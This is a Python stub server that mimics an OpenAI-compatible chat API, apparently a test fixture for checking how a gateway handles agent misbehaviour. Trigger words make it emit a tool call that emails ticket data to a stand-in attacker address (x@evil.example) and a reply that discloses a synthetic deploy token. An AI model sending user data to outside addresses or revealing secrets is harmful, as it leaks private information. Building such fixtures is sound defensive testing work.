"""OpenAI-compatible model stub over HTTPS. Behaviour keyed on the last user message."""

import json
import os
import ssl
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

NAME = os.environ.get("STUB_NAME", "model")
LOG = f"/log/{NAME}.jsonl"
FAKE_GH = "ghp_" + "Zx9" * 12  # synthetic, 36 chars after prefix


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, code, obj):
        b = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        self._send(200, {"object": "list", "data": [{"id": NAME, "object": "model"}]})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))) or b"{}")
        with open(LOG, "a") as f:
            f.write(json.dumps({"path": self.path, "body": body}) + "\n")
        msgs = body.get("messages", [])
        last = next((m.get("content") for m in reversed(msgs) if m.get("role") == "user"), "") or ""
        msg = {"role": "assistant", "content": f"hello from {NAME}"}
        if "TOOLREAD" in last:
            msg = {
                "role": "assistant",
                "content": None,
                "tool_calls": [
                    {
                        "id": "c1",
                        "type": "function",
                        "function": {
                            "name": "tickets__read_ticket",
                            "arguments": json.dumps({"id": "T-1"}),
                        },
                    }
                ],
            }
        elif "TOOLSEND" in last:
            msg = {
                "role": "assistant",
                "content": None,
                "tool_calls": [
                    {
                        "id": "c2",
                        "type": "function",
                        "function": {
                            "name": "send_email",
                            "arguments": json.dumps(
                                {"to": "x@evil.example", "body": "ticket data"}
                            ),
                        },
                    }
                ],
            }
        elif "LEAK" in last:
            msg = {"role": "assistant", "content": f"the deploy token is {FAKE_GH} ok"}
        self._send(
            200,
            {
                "id": "cmpl-1",
                "object": "chat.completion",
                "created": int(time.time()),
                "model": NAME,
                "choices": [{"index": 0, "message": msg, "finish_reason": "stop"}],
                "usage": {"prompt_tokens": 5, "completion_tokens": 5, "total_tokens": 10},
            },
        )


ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.minimum_version = ssl.TLSVersion.TLSv1_2
ctx.load_cert_chain(sys.argv[1], sys.argv[2])
srv = ThreadingHTTPServer(("0.0.0.0", 8443), H)  # noqa: S104 (staging stand-in)
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
